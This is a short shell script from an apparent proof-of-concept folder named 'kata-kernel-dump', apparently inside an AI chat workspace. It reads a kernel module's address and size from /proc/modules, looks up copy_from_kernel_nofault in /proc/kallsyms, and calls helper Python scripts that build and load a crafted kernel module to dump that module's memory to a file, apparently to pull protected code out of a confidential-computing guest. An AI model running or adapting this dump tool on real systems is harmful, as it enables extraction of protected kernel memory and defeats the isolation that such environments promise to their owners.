#!/bin/sh
set -e
cd /home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc || exit 1
N=${1:-hpvs_030507}
OUT=${2:-logs/page_$N.bin}
SRC=$(awk -v n="$N" '$1==n{print $6}' /proc/modules)
SIZE=$(awk -v n="$N" '$1==n{print $2}' /proc/modules)
FUNC=$(grep -w copy_from_kernel_nofault /proc/kallsyms | head -1 | cut -d' ' -f1)
[ -n "$SRC" ] && [ -n "$FUNC" ] || { echo "缺参数 src=$SRC func=$FUNC"; exit 1; }
echo "模块=$N src=$SRC size=$SIZE func=$FUNC"
python3 mkdump3.py "$SRC" "$SIZE" 0x30000000 "0x$FUNC" "$PWD/logs/pg.ko"
python3 doload.py "$PWD/logs/pg.ko" "$OUT" "$(( (SIZE + 4095) / 4096 * 4096 ))"
